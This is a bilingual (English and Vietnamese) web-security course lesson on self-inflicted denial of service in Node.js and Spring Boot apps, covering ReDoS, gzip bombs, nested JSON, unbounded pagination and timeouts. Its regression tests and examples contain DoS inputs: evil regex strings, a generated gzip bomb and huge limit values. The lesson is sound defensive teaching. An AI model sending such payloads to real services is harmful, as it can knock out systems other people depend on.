<p><strong>How do engineers systematically detect and test for self-inflicted DoS before production?</strong></p>
<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Step 1</span><span class="lz-t">Static regex &amp; code scan</span><span class="lz-d">Run <code>eslint-plugin-security</code> (<code>detect-unsafe-regex</code>), Semgrep, CodeQL (<a href="/courses/web-security/learn?lessonSlug=sec-10-2-cong-cu">Lesson 10.2</a>), or dedicated ReDoS checkers like <code>recheck</code> / <code>redos-detector</code> in CI.</span></div>
  <div class="lz-step"><span class="lz-k">Step 2</span><span class="lz-t">Dependency audit</span><span class="lz-d">Run <code>npm audit</code> (<a href="/courses/web-security/learn?lessonSlug=sec-8-1-npm-audit">Lesson 8.1</a>) to catch ReDoS CVEs (like <code>semver</code> or <code>ansi-regex</code>) hidden in third-party libraries.</span></div>
  <div class="lz-step"><span class="lz-k">Step 3</span><span class="lz-t">Adversarial unit tests</span><span class="lz-d">Add timing assertions on evil strings (<code>'a'.repeat(5000) + '!'</code> &lt; 15 ms), 500-level JSON payloads, 5 MB gzip bombs, and <code>?limit=999999</code> in your test suite.</span></div>
  <div class="lz-step"><span class="lz-k">Step 4</span><span class="lz-t">Staging load &amp; lag check</span><span class="lz-d">Monitor Node.js Event Loop Lag and RAM under realistic stress in staging (see <a href="/courses/performance-load-testing">Performance &amp; Load Testing</a> and <a href="/courses/observability-monitoring">Observability &amp; Monitoring</a>).</span></div>
</div>

<p>With Lesson 6.4 complete, you have covered all four server-side abuse vectors in <strong>Chapter 6</strong> — ready for the hands-on Chapter 6 Lab next:</p>
<div class="lz-map">
  <div class="lz-node"><span class="lz-badge">6.1</span><div class="lz-nbody"><div class="lz-ntitle"><a href="/courses/web-security/learn?lessonSlug=sec-6-1-ssrf">SSRF</a></div><div class="lz-nsub">Stop your server from fetching Cloud Metadata or internal LAN hosts on behalf of attackers.</div></div></div>
  <div class="lz-node"><span class="lz-badge">6.2</span><div class="lz-nbody"><div class="lz-ntitle"><a href="/courses/web-security/learn?lessonSlug=sec-6-2-upload">Safe file uploads</a></div><div class="lz-nsub">Verify magic bytes, cap file size, strip active MIME types, and store outside web root (R2/S3).</div></div></div>
  <div class="lz-node"><span class="lz-badge">6.3</span><div class="lz-nbody"><div class="lz-ntitle"><a href="/courses/web-security/learn?lessonSlug=sec-6-3-xml-deser">Dangerous parsing</a></div><div class="lz-nsub">Disable XML DTD/XXE, ban unsafe YAML/deserialisers, and block JavaScript Prototype Pollution.</div></div></div>
  <div class="lz-node"><span class="lz-badge">6.4</span><div class="lz-nbody"><div class="lz-ntitle">DoS in your own code (this lesson)</div><div class="lz-nsub">Eliminate ReDoS, cap streams &amp; gzip expansion, guard JSON depth, clamp pagination, and set timeouts.</div></div></div>
  <div class="lz-node"><span class="lz-badge">6.5</span><div class="lz-nbody"><div class="lz-ntitle"><a href="/courses/web-security/learn?lessonSlug=sec-6-5-lab">Chapter 6 Lab &amp; Project Milestone</a></div><div class="lz-nsub">Audit and harden SSRF, uploads, parsing, and DoS limits together on a full mini-app.</div></div></div>
</div>

<h3>7. Lock it down with automated regression tests</h3>
<p>A size limit or safe regex that only exists in your memory gets accidentally undone during a late-night refactor ("let me bump the JSON limit to 20 MB real quick..."). Lock every boundary from Demos 1–3 into an automated test file using Node.js's built-in <code>node:test</code> runner so CI catches any regression immediately:</p>

<pre><code class="language-javascript"><span class="tok-comment">// Run locally: node --test chay/sec-6-4-redos/04-test-hoi-quy-dos.mjs</span>
test('2. Safe username validator rejects ReDoS evil string in under 15 ms', () =&gt; {
  const evil = 'a'.repeat(50) + '!';
  const t0 = performance.now();
  const res = validateUsernameSafe(evil);
  const elapsedMs = performance.now() - t0;
  assert.equal(res.ok, false);
  assert.match(res.reason, /ERR_FORMAT/);
  assert.ok(elapsedMs &lt; 15, &#96;expected &lt; 15ms, got &#36;{elapsedMs}ms&#96;);
});

test('5. gunzipBounded blocks 5 MB gzip bomb (~5 KB compressed) with HTTP 413', async () =&gt; {
  const bomb = zlib.gzipSync(Buffer.alloc(5 * 1024 * 1024, 'A'), { level: 9 });
  assert.ok(bomb.length &lt; MAX_RAW_BYTES, 'compressed bomb must be smaller than raw cap');

  await assert.rejects(
    () =&gt; gunzipBounded(Readable.from([bomb])),
    (err) =&gt; err.statusCode === 413 &amp;&amp; err.code === 'ERR_DECOMPRESSED_TOO_LARGE',
  );
});</code></pre>

<div class="out">✔ 1. Safe username validator accepts valid ASCII username (0.454709ms)
✔ 2. Safe username validator rejects ReDoS evil string in under 15 ms (0.17325ms)
✔ 3. Length guard rejects 50,000-char string BEFORE regex runs (0.070083ms)
✔ 4. readStreamBounded aborts oversized chunked stream early with HTTP 413 (0.893625ms)
✔ 5. gunzipBounded blocks 5 MB gzip bomb (~5 KB compressed) with HTTP 413 (18.138ms)
✔ 6. gunzipBounded allows small legitimate gzipped JSON payload (0.961084ms)
✔ 7. assertMaxJsonDepth rejects 500-level nested JSON without stack overflow (0.239ms)
✔ 8. Pagination clamping, batch limit, and O(n+m) Set lookup enforce strict bounds (0.157125ms)
ℹ tests 8
ℹ suites 0
ℹ pass 8
ℹ fail 0
ℹ cancelled 0
ℹ skipped 0
ℹ todo 0
ℹ duration_ms 84.188667</div>

<h3>8. How teams handle self-inflicted DoS in production</h3>
<p>At mature engineering companies (and during your OJT PR reviews), resource-consumption defenses are part of the standard code-review checklist (see <a href="/courses/devsecops">DevSecOps: Security in CI/CD</a>):</p>
<ol>
  <li><strong>No unreviewed regexes in PRs:</strong> every new regex touching user input must have a length check beforehand, zero nested/overlapping quantifiers, and ideally pass an automated checker (<code>recheck</code> / Semgrep / ESLint security plugin) in CI. Prefer well-tested parsers (<code>new URL()</code>, Zod's built-in <code>z.string().max(254).email()</code>, <code>validator</code>) over hand-rolled complex regexes.</li>
  <li><strong>Per-route payload budgets:</strong> default JSON limit stays small (<code>64kb</code>–<code>100kb</code>); file uploads never travel as Base64 inside JSON — they go through multipart streams with hard caps or direct presigned uploads to R2/S3 with bucket lifecycle cleanup.</li>
  <li><strong>Every list endpoint has a hard ceiling:</strong> pagination DTOs clamp <code>limit</code> (e.g. max <code>100</code>), arrays have <code>.max(50)</code>, and database queries carry a <code>statement_timeout</code> so one slow query cannot hold a connection pool slot forever.</li>
  <li><strong>Timeouts at every hop:</strong> Nginx <code>client_body_timeout</code> + <code>client_header_timeout</code>, Node.js <code>headersTimeout</code> + <code>requestTimeout</code>, and outbound <code>AbortSignal.timeout(5000)</code> on every upstream <code>fetch()</code> call.</li>
  <li><strong>Event Loop Lag &amp; memory alerts:</strong> production dashboards track Node.js Event Loop Lag (via <code>perf_hooks.monitorEventLoopDelay()</code>) and V8 heap usage (see <a href="/courses/observability-monitoring">Observability &amp; Monitoring</a>) — a sudden Event Loop Lag spike with low request volume is the classic fingerprint of ReDoS!</li>
</ol>

<div class="callout ok">
<p><strong>Apply this straight to your ongoing course project (e.g. LabFlow, MiniLMS, or your SWP391 project):</strong> check three concrete hotspots that appear in almost every student API:</p>
<ul>
  <li><strong>Register / search regex:</strong> e.g. <code>POST /api/auth/register</code> validating usernames/emails with a copied regex, or <code>GET /api/rooms?q=...</code> calling <code>new RegExp(req.query.q)</code> directly → add a length cap first, use a linear pattern, and never pass raw user input into <code>new RegExp()</code>.</li>
  <li><strong>Unclamped list endpoint:</strong> e.g. <code>GET /api/bookings?limit=999999</code> passing <code>take: Number(req.query.limit) || 20</code> into Prisma → clamp <code>limit</code> to <code>1..100</code>.</li>
  <li><strong>Base64 image inside JSON:</strong> e.g. bumping global <code>express.json({ limit: '50mb' })</code> for an avatar or room-photo endpoint → keep global JSON at <code>64kb</code> and move uploads to multipart or presigned R2/S3 URLs (<a href="/courses/web-security/learn?lessonSlug=sec-6-2-upload">Lesson 6.2</a>).</li>
</ul>
<p><strong>30-second "grep your codebase" checklist:</strong> run this command in your project repository and inspect every matching line:</p>
</div>
<pre><code class="language-bash"><span class="tok-comment"># Run inside your own project repo (e.g. LabFlow / SWP391) to spot DoS hotspots fast</span>
grep -rn "new RegExp&#92;|express.json(&#92;|take: Number(req.query" src/</code></pre>

<p>Compare the common half-measures developers assume are safe against what actually holds in production:</p>
<table>
  <thead>
    <tr>
      <th>Insufficient fix (people think it is enough)</th>
      <th>Why it still fails</th>
      <th>Production-grade fix</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td>Wrapping a regex in <code>setTimeout</code> / <code>Promise.race</code></td>
      <td>Regex runs synchronously on the Event Loop; the timeout cannot fire until backtracking finishes</td>
      <td>Cap string length first + rewrite to a linear regex or use RE2 (or isolate untrusted user regex in a killable Worker thread)</td>
    </tr>
    <tr>
      <td>Checking <code>req.headers['content-length']</code> alone</td>
      <td>Bypassed by <code>Transfer-Encoding: chunked</code> (no header) or <code>Content-Encoding: gzip</code> bombs</td>
      <td>Count actual bytes on the stream (early <code>destroy()</code> + HTTP <code>413</code>) AND cap decompressed bytes (or set <code>inflate: false</code>)</td>
    </tr>
    <tr>
      <td>Raising <code>express.json({ limit: '50mb' })</code> globally</td>
      <td>Opens every single endpoint to effortless RAM exhaustion (OOM)</td>
      <td>Keep global limit <code>64kb</code>–<code>100kb</code>; attach higher limit to one specific route or upload files via presigned URLs</td>
    </tr>
    <tr>
      <td>Calling <code>zlib.gunzipSync(buf)</code> then checking <code>out.length</code></td>
      <td>Memory is already allocated (and server may already OOM) before <code>out.length</code> runs</td>
      <td>Stream through <code>zlib.createGunzip()</code> and destroy the stream the instant decompressed bytes cross the ceiling</td>
    </tr>
    <tr>
      <td>Only removing nested quantifiers <code>(a+)+</code></td>
      <td>Polynomial <code>O(n^2)</code> regexes (like <code>^.*.*=$</code>) still stall CPU on long strings</td>
      <td>Enforce strict <code>maxLength</code> on every string field BEFORE regex AND avoid overlapping/adjacent wildcards</td>
    </tr>
    <tr>
      <td>Trusting <code>take: Number(req.query.limit) || 20</code></td>
      <td><code>?limit=999999</code> dumps the entire table into RAM and freezes JSON serialisation</td>
      <td>Clamp <code>limit</code> on the server (<code>Math.min(Math.max(1, limit), 100)</code>) and cap batch array sizes</td>
    </tr>
    <tr>
      <td>Setting limits only in Express, not Nginx</td>
      <td>Slowloris and huge uploads still tie up Node.js sockets before Express rejects them</td>
      <td>Enforce limits at BOTH Nginx (<code>client_max_body_size</code>, timeouts) and the application server</td>
    </tr>
    <tr>
      <td>Relying solely on per-IP rate limiting</td>
      <td>Even 5 requests from 1 IP can freeze CPU for minutes via ReDoS or OOM via 50 MB bodies</td>
      <td>Fix algorithmic/regex complexity and enforce size caps first; layer rate limiting on top</td>
    </tr>
  </tbody>
</table>

<h3>9. What interviewers will ask</h3>
<ol>
  <li><strong>"Explain ReDoS in Node.js — why is a single 30-byte request enough to take down the entire API, and does <code>Promise.race</code> with a timeout fix it?"</strong><br>
  <em>How to answer:</em> V8's regex engine uses backtracking NFA. Patterns with nested quantifiers like <code>([a-zA-Z0-9]+)+$</code> or overlapping branches take exponential <code>O(2^n)</code> time on a crafted non-matching string. Because Node.js executes JavaScript synchronously on a single Event Loop thread, that one regex pegs CPU to 100% and freezes every other user's requests. <code>Promise.race</code> + <code>setTimeout</code> does <strong>not</strong> fix it because the timer callback cannot run until the synchronous regex returns. Fix it by capping string length before regex, rewriting to a linear-time pattern, or using a linear-time engine like RE2.</li>
  <li><strong>"How can a 5 KB HTTP request consume 5 MB or more of RAM on your server even when Nginx enforces <code>client_max_body_size 1m</code>?"</strong><br>
  <em>How to answer:</em> A <strong>gzip decompression bomb (CWE-409)</strong> using <code>Content-Encoding: gzip</code>. Repeating characters compress over 1,000x, so a 5 KB compressed request passes Nginx's 1 MB raw limit and explodes in RAM if your middleware auto-inflates it without a decompressed-byte ceiling. Defense: disable request-body inflation (<code>express.json({ inflate: false })</code>) if unused, or decompress via a stream that counts decompressed bytes and destroys the stream immediately on overflow (HTTP <code>413</code>).</li>
  <li><strong>"Your API allows <code>GET /orders?limit=20</code>. What happens if someone sends <code>?limit=1000000</code>, and what other hidden size limits should an API enforce?"</strong><br>
  <em>How to answer:</em> That is <strong>OWASP API4:2023 Unrestricted Resource Consumption</strong>: an unclamped <code>limit</code> forces the DB and backend to load and serialise the entire table into RAM. Always clamp pagination <code>limit</code> server-side (e.g. <code>1..100</code>), cap batch array lengths, cap JSON nesting depth (preventing recursive stack overflows), set HTTP <code>headersTimeout</code>/<code>requestTimeout</code> against Slowloris, and set DB <code>statement_timeout</code>.</li>
  <li><strong>"Does switching from Node.js to Spring Boot (Java) eliminate ReDoS?"</strong><br>
  <em>How to answer:</em> No! Java's built-in <code>java.util.regex.Pattern</code> is also a backtracking NFA engine. Instead of freezing 1 Event Loop thread, an attacker simply sends enough tiny ReDoS requests to occupy Tomcat's worker thread pool (default 200 threads), bringing the entire Spring Boot app down. In Java, use linear regexes, possessive quantifiers (<code>++</code>), length caps (<code>@Size</code>), or Google's linear-time <code>re2j</code> library — plus Tomcat/Spring Data caps like <code>spring.data.web.pageable.max-page-size</code>.</li>
</ol>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok">
<ol>
  <li><strong>Run all four demos locally</strong> from your workspace root and observe the real Event Loop lag, 1,022x gzip bomb block, stack overflow guard, and <code>O(n^2)</code> vs <code>O(n)</code> timings:
    <code>node chay/sec-6-4-redos/01-redos-dong-bang-event-loop.mjs</code>,
    <code>node chay/sec-6-4-redos/02-payload-va-bom-giai-nen.mjs</code>,
    <code>node chay/sec-6-4-redos/03-gioi-han-phan-trang-va-o-n2.mjs</code>, and
    <code>node --test chay/sec-6-4-redos/04-test-hoi-quy-dos.mjs</code>.</li>
  <li><strong>Implement <code>validateTagListSafe(tags)</code></strong> in <code>chay/sec-6-4-redos/03-gioi-han-phan-trang-va-o-n2.mjs</code> right at the <code>// TODO (Bai tap Thuc hanh)</code> marker with four strict guards: (a) <code>tags</code> is an Array with length <code>&lt;= 20</code> (otherwise throw <code>Error('ERR_TOO_MANY_TAGS')</code>); (b) each item is a string of length <code>1..32</code> checked <em>before</em> running regex; (c) each tag matches linear regex <code>/^[a-z0-9-]+$/</code>; (d) deduplicate in <code>O(n)</code> using a <code>Set</code> and return the array of unique tags.</li>
  <li><strong>Add Test #9</strong> inside <code>chay/sec-6-4-redos/04-test-hoi-quy-dos.mjs</code> importing <code>validateTagListSafe</code> and verifying: a 21-item array throws <code>ERR_TOO_MANY_TAGS</code>, an overly long 5,000-char tag is rejected in <code>&lt; 5 ms</code>, and <code>['node-js', 'security', 'node-js']</code> returns <code>['node-js', 'security']</code>.</li>
  <li><strong>Start the local HTTP lab</strong> <code>node chay/sec-6-4-redos/05-lab-http-cuc-bo.mjs</code> (on <code>127.0.0.1:18564</code> only) and send the three <code>curl</code> probes from Section 5A, then press <code>Ctrl+C</code> to stop the server cleanly.</li>
</ol>
<p><strong>Done when:</strong> <code>node --test chay/sec-6-4-redos/04-test-hoi-quy-dos.mjs</code> prints <code>tests 9</code>, <code>pass 9</code>, <code>fail 0</code>, and <code>curl</code> against <code>/safe/check-username</code> with a 100 KB payload returns HTTP <code>413 Payload Too Large</code>.</p>
</div>

<h3>🗂 Key terms</h3>
<div class="kv-grid">
  <div class="kv"><span class="k">ReDoS (Regular Expression DoS)</span><span class="v">CPU exhaustion caused by a backtracking regex taking exponential or quadratic time on a crafted non-matching string (CWE-1333).</span></div>
  <div class="kv"><span class="k">Catastrophic Backtracking</span><span class="v">Exponential search explosion inside an NFA regex engine when nested quantifiers or overlapping branches fail near the end of an input.</span></div>
  <div class="kv"><span class="k">Event Loop Lag</span><span class="v">The delay between when a Node.js timer or callback is scheduled to run and when it actually runs — spikes sharply when synchronous CPU work blocks the thread.</span></div>
  <div class="kv"><span class="k">Asymmetric DoS</span><span class="v">An application-layer attack where tiny attacker effort (one 30-byte request) triggers massive server CPU or RAM consumption.</span></div>
  <div class="kv"><span class="k">Decompression Bomb (Gzip / Zip Bomb)</span><span class="v">A tiny compressed payload that expands hundreds or thousands of times during decompression to exhaust server RAM or disk (CWE-409).</span></div>
  <div class="kv"><span class="k">RE2 (Linear-time Regex Engine)</span><span class="v">A DFA-based regex engine that guarantees linear O(n) execution time and cannot suffer catastrophic backtracking.</span></div>
  <div class="kv"><span class="k">Slowloris</span><span class="v">A trickle-rate DoS attack holding many HTTP connections open by sending headers slowly until the server runs out of connection slots.</span></div>
  <div class="kv"><span class="k">HTTP 413 Payload Too Large</span><span class="v">Standard status code returned when a server aborts a request whose raw or decompressed body exceeds the configured byte cap.</span></div>
</div>

<h3>📌 Summary</h3>
<ul>
  <li>Application-layer DoS in your own code needs no botnet: a single 30-byte ReDoS string, a 5 KB gzip bomb, a 72 KB deeply nested JSON tree, or <code>?limit=999999</code> can freeze or OOM your server from one laptop.</li>
  <li>Node.js runs JavaScript on one Event Loop thread, so synchronous regex backtracking freezes <em>every</em> concurrent user — and <code>setTimeout</code> / <code>Promise.race</code> cannot cancel a running synchronous regex.</li>
  <li>Defeat ReDoS with two rules: always cap input length <strong>before</strong> running regex, and write strictly linear regexes (zero nested quantifiers or overlapping wildcards) or use a linear-time engine like RE2.</li>
  <li>Never trust <code>Content-Length</code> alone: count actual bytes on the incoming stream, abort early with HTTP <code>413</code>, cap decompressed bytes on <code>gzip</code> streams (or set <code>inflate: false</code>), and enforce an iterative JSON depth cap.</li>
  <li>Clamp every pagination <code>limit</code> and batch array size on the server (OWASP <code>API4:2023</code>), replace <code>O(n^2)</code> nested array lookups with <code>Set</code>/<code>Map</code>, and configure timeouts in both Nginx and Node.js / Spring Boot Tomcat.</li>
  <li>Keep global JSON body limits tight (<code>64kb</code>–<code>100kb</code>) and lock every CPU/size/depth/pagination boundary down with automated regression tests so a quick refactor never re-opens a DoS hole.</li>
</ul>

<a class="link-card" href="https://owasp.org/www-community/attacks/Regular_expression_Denial_of_Service_-_ReDoS" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OWASP — Regular expression Denial of Service (ReDoS)</span><span class="lc-sub">Official OWASP guide explaining Evil Regex patterns, NFA backtracking mechanics, and concrete vulnerable examples.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Denial_of_Service_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">OWASP Denial of Service Cheat Sheet</span><span class="lc-sub">Practical defense checklist covering ReDoS, payload limits, decompression bombs, timeouts, and architectural protections.</span></span>
</a>
<a class="link-card" href="https://cwe.mitre.org/data/definitions/1333.html" target="_blank" rel="noopener">
  <span class="lc-ico">📚</span>
  <span class="lc-body"><span class="lc-title">MITRE CWE-1333 — Inefficient Regular Expression Complexity</span><span class="lc-sub">Formal specification of ReDoS, including both exponential and polynomial complexity cases and mitigation strategies.</span></span>
</a>
<a class="link-card" href="https://cwe.mitre.org/data/definitions/400.html" target="_blank" rel="noopener">
  <span class="lc-ico">📚</span>
  <span class="lc-body"><span class="lc-title">MITRE CWE-400 — Uncontrolled Resource Consumption</span><span class="lc-sub">Umbrella weakness covering memory exhaustion, decompression bombs, unbounded recursion, and missing quotas.</span></span>
</a>
<a class="link-card" href="https://owasp.org/API-Security/" target="_blank" rel="noopener">
  <span class="lc-ico">🔐</span>
  <span class="lc-body"><span class="lc-title">OWASP API Security Top 10 (API4:2023 Unrestricted Resource Consumption)</span><span class="lc-sub">Reference guide for API-specific resource limits: pagination ceilings, batch limits, payload caps, and timeouts.</span></span>
</a>
<a class="link-card" href="https://nodejs.org/api/http.html" target="_blank" rel="noopener">
  <span class="lc-ico">⚙️</span>
  <span class="lc-body"><span class="lc-title">Node.js Official Docs — node:http Server Timeouts</span><span class="lc-sub">Authoritative documentation for headersTimeout, requestTimeout, keepAliveTimeout, and maxHeadersCount.</span></span>
</a>
<a class="link-card" href="/courses/ddos-protection">
  <span class="lc-ico">🧭</span>
  <span class="lc-body"><span class="lc-title">Course: DDoS Protection &amp; Traffic Defense</span><span class="lc-sub">Learn the other half of DoS defense: network/volumetric DDoS, WAF rules, rate limiting, and traffic scrubbing at the edge.</span></span>
</a>
<a class="link-card" href="/courses/nginx">
  <span class="lc-ico">🧭</span>
  <span class="lc-body"><span class="lc-title">Course: Nginx</span><span class="lc-sub">Master client_max_body_size, timeout directives, reverse-proxy buffering, and edge rate limiting on your VPS.</span></span>
</a>
</div>
<div class="ml-vi">
<span class="eyebrow">Chương 6 · Bài 6.4 · Từ chối dịch vụ ở tầng ứng dụng</span>
<h2>Tự gây từ chối dịch vụ trong code của mình — ReDoS, payload khổng lồ và giới hạn kích thước</h2>
<p class="lead">Phần lớn sinh viên khi nghe <strong>DoS (Denial of Service — Từ chối dịch vụ)</strong> đều nghĩ ngay tới một mạng lưới hàng trăm nghìn máy bị nhiễm mã độc (botnet) dội hàng gigabit rác làm sập băng thông mạng. Đó là <em>DDoS tầng mạng / lưu lượng (volumetric DDoS)</em>, và các dịch vụ biên như Cloudflare sinh ra để chặn nó (xem khoá <a href="/courses/ddos-protection">DDoS Protection &amp; Traffic Defense</a>). Bài này nói về một mối nguy hiểm âm thầm hơn, rẻ hơn nhiều và Cloudflare <strong>KHÔNG</strong> phải lúc nào cũng cứu nổi bạn: <strong>tự gây từ chối dịch vụ ngay trong chính code của mình (Application-layer DoS — DoS tầng ứng dụng)</strong> — nơi chỉ cần <strong>MỘT chiếc laptop</strong> gửi <strong>MỘT request HTTP dài 30 byte</strong> (hoặc một gói nén 5 KB, hay <code>?limit=999999</code>) là đủ đóng băng 100% CPU hoặc làm nổ RAM máy chủ trong vài giây. Bạn sẽ mổ xẻ <strong>ReDoS</strong> (<strong>CWE-1333</strong>), <strong>payload khổng lồ &amp; JSON lồng sâu</strong> (<strong>CWE-400</strong>, <strong>CWE-770</strong>), <strong>bom giải nén</strong> (<strong>CWE-409</strong>), và <strong>phân trang không trần / thiếu timeout</strong> (<strong>OWASP API4:2023</strong>; ánh xạ trong <strong>OWASP Top 10:2025</strong> sang <strong>A06:2025 Thiết kế không an toàn — Insecure Design</strong>, <strong>A10:2025 Xử lý sai tình huống ngoại lệ — Mishandling of Exceptional Conditions</strong> và <strong>A02:2025 Cấu hình bảo mật sai — Security Misconfiguration</strong>). Bạn sẽ tận mắt thấy V8 đóng băng Event Loop trên Node.js, kích hoạt rồi chặn đứng bom gzip khuếch đại hơn 1.000 lần, gia cố cả Node.js/Nginx lẫn Spring Boot, và khoá chặt mọi chốt chặn bằng 8 test hồi quy tự động.</p>

<div class="callout warn"><strong>Ranh giới đạo đức trước tiên:</strong> mọi chuỗi độc ReDoS, bom giải nén gzip, JSON lồng sâu và lab HTTP cục bộ trong bài này CHỈ chạy trong script Node.js trên máy cá nhân hoặc tại <code>127.0.0.1</code>. Tuyệt đối không gửi chuỗi thử ReDoS, body khổng lồ, bom gzip hay truy vấn không trần tới cổng trường đại học, VPS của bạn bè hay bất kỳ API sản xuất nào khi chưa có phép bằng văn bản — chỉ một request ReDoS vô tình cũng đủ đánh sập dịch vụ thật của mọi người dùng.</div>

<h3>1. Tự bắn vào chân: vì sao 1 request 30 byte có thể làm sập cả server? (Từ số 0)</h3>
<p>Bắt đầu bằng một hình ảnh đời thường dễ nhớ. Tưởng tượng bạn mở một quán cà phê rất đông khách nhưng chỉ có <strong>một nhân viên thu ngân duy nhất siêu nhanh</strong> (đây chính là <strong>Event Loop — Vòng lặp sự kiện của Node.js</strong>: một luồng chạy JavaScript duy nhất phục vụ hàng trăm hay hàng nghìn người dùng đồng thời bằng cách xử lý từng việc cực nhanh trong vài phần nghìn giây rồi chuyển sang người kế tiếp). Hễ ai cũng gọi món bình thường, cả hàng dài trôi vù vù.</p>
<p>Bây giờ, một kẻ phá rối bước lên quầy, đưa một <strong>mẩu giấy bé xíu</strong> — chỉ dài 30 ký tự — ghi một câu đố mẹo mà luật kiểm tra của quán bắt nhân viên phải thử hàng triệu tổ hợp mới được kết luận là "không hợp lệ". Nhân viên đứng đơ tại quầy suốt 60 giây để nhẩm câu đố đó. Phía sau, <strong>99 vị khách bình thường</strong> không thể đặt món, không thể thanh toán, đành bỏ về cùng lỗi timeout (hết giờ chờ). Kẻ phá rối chẳng cần thuê cả đội quân; hắn chỉ lợi dụng đúng một luật kiểm tra viết dở ngay trong quán của bạn.</p>
<p>Và nếu một kẻ phá rối khác không thèm đố mẹo, mà lùi hẳn một <strong>xe tải rác</strong> đổ vào cửa quán (body JSON nặng 50 MB), hoặc đưa cho nhân viên một <strong>viên nén hút chân không nhỏ xíu</strong> nhưng hễ cắt vỏ bọc là bung phồng thành cả núi bọt xốp (<strong>bom giải nén gzip — decompression bomb</strong>)? Quán hết sạch chỗ chứa (RAM) rồi sập nguồn — <strong>OOM (Out of Memory — Tràn bộ nhớ)</strong> — dù chỉ có đúng một người bước vào!</p>

<p>Giới bảo mật gọi kiểu tấn công này là <strong>Asymmetric DoS (DoS bất đối xứng — Tấn công cạn kiệt tài nguyên tầng ứng dụng)</strong>: kẻ tấn công bỏ ra chi phí cực nhỏ (1 laptop, vài chục byte băng thông), còn máy chủ của bạn phải gánh <strong>gấp hàng nghìn tới hàng triệu lần CPU hoặc RAM</strong> để xử lý. Đừng tưởng chuyển sang backend đa luồng như <strong>Java / Spring Boot</strong> là miễn nhiễm: máy chủ Tomcat nhúng mặc định của Spring Boot có <code>200</code> luồng xử lý (worker threads), nên kẻ xấu chỉ cần gửi đồng thời 200 request ReDoS nhỏ xíu (tổng cộng vài kilobyte!) là ghim cứng cả 200 luồng ở mức 100% CPU và làm tê liệt toàn bộ JVM.</p>

<p><strong>Sinh viên và lập trình viên mới đi làm hay vô tình "gài bom" này ở đâu trong đồ án SWP391, thực tập OJT và VPS chạy thật?</strong></p>
<ul>
  <li><strong>Copy-paste biểu thức chính quy (regex) "xịn" trên mạng:</strong> chép vội regex kiểm tra email, URL hay Markdown chứa lượng từ lồng nhau như <code>([a-zA-Z0-9]+)+</code> mà không bao giờ thử xem nó chạy mất bao lâu khi gặp chuỗi <em>không khớp</em>.</li>
  <li><strong>Nâng giới hạn body toàn cục "cho hết báo lỗi":</strong> gặp lỗi <code>413 Payload Too Large</code> khi một chức năng tải ảnh dạng Base64, thế là gõ nhanh <code>app.use(express.json({ limit: '50mb' }))</code> mở toang cho <em>toàn bộ</em> API!</li>
  <li><strong>Quên đặt trần phân trang (pagination):</strong> viết <code>prisma.booking.findMany({ take: Number(req.query.limit) || 20 })</code> để ai cũng truyền được <code>?limit=1000000</code>.</li>
  <li><strong>Bỏ quên nén dữ liệu và độ sâu lồng nhau:</strong> tin vào header <code>Content-Length</code> bé xíu trên gói <code>Content-Encoding: gzip</code>, hoặc chạy hàm đệ quy duyệt trực tiếp JSON do người dùng gửi lên.</li>
</ul>

<div class="note-ct"><strong>Bài học từ một dự án sinh viên thật đang chạy production:</strong> ngày 14/11/2026, khi tái hiện luồng tải tệp lên trên MinIO lab (chưa ghi nhận bị khai thác trên production), backend của một dự án sinh viên thật phát hiện khi người dùng tải trực tiếp tệp quá cỡ qua URL ký sẵn (presigned URL) lên R2 rồi bị tuyến <code>/files/upload/presign-r2/complete</code> từ chối, object quá cỡ đó vẫn nằm lại vĩnh viễn trên kho lưu trữ. Bản vá đã sửa bước <code>complete</code> phải xoá ngay object quá cỡ (cùng với việc kiểm tra quyền sở hữu key). Sự việc thật đó nhắc ta một nguyên tắc cốt lõi của bài này: <strong>kiểm tra kích thước quá muộn — hoặc từ chối mà không dừng sớm và dọn tài nguyên đã tiêu thụ — vẫn để kẻ xấu làm cạn RAM, ổ đĩa hoặc hạn mức kho lưu trữ của bạn.</strong></div>

<p>Hãy giữ bảng 5 họ lỗi này trước mắt khi ta lần lượt mổ xẻ và vá từng lỗ hổng:</p>
<table>
  <thead>
    <tr>
      <th>Họ tự gây DoS trong code</th>
      <th>Dữ liệu kích nổ</th>
      <th>Hậu quả trên máy chủ</th>
      <th>CWE &amp; OWASP</th>
      <th>Lớp phòng thủ chính</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td><strong>ReDoS (Quay lui bùng nổ)</strong></td>
      <td>Chuỗi 25–40 ký tự sai ở đúng ký tự cuối</td>
      <td>100% CPU, đóng băng Event Loop Node.js với mọi người dùng</td>
      <td><code>CWE-1333</code> · <code>A06:2025</code> / <code>A10:2025</code></td>
      <td>Giới hạn độ dài TRƯỚC regex + viết regex tuyến tính (hoặc dùng engine RE2)</td>
    </tr>
    <tr>
      <td><strong>Payload HTTP khổng lồ</strong></td>
      <td>Body JSON/form 50 MB hoặc luồng chunked bất tận</td>
      <td>Tràn V8 heap (OOM crash), nghẽn bộ phân tích</td>
      <td><code>CWE-400</code>, <code>CWE-770</code> · <code>A02:2025</code> / <code>API4:2023</code></td>
      <td>Đếm byte chặt theo từng route trên luồng + Nginx <code>client_max_body_size</code></td>
    </tr>
    <tr>
      <td><strong>Bom giải nén (Gzip / Zip)</strong></td>
      <td>Gói <code>Content-Encoding: gzip</code> ~5 KB bung hơn 1.000 lần</td>
      <td>RAM tăng vọt tức thì từ request nhỏ xíu</td>
      <td><code>CWE-409</code> · <code>A10:2025</code> / <code>API4:2023</code></td>
      <td>Giải nén từng mảnh (stream) có trần byte <em>sau giải nén</em> + <code>destroy()</code> sớm</td>
    </tr>
    <tr>
      <td><strong>JSON lồng nhau quá sâu</strong></td>
      <td>Payload chỉ ~72 KB nhưng lồng 12.000 tầng</td>
      <td><code>RangeError: Maximum call stack size exceeded</code> (tràn ngăn xếp)</td>
      <td><code>CWE-400</code> · <code>A10:2025</code></td>
      <td>Kiểm độ sâu JSON bằng vòng lặp (ngăn xếp tự quản lý, vd tối đa 20 tầng)</td>
    </tr>
    <tr>
      <td><strong>Phân trang không trần, O(n^2) &amp; Slowloris</strong></td>
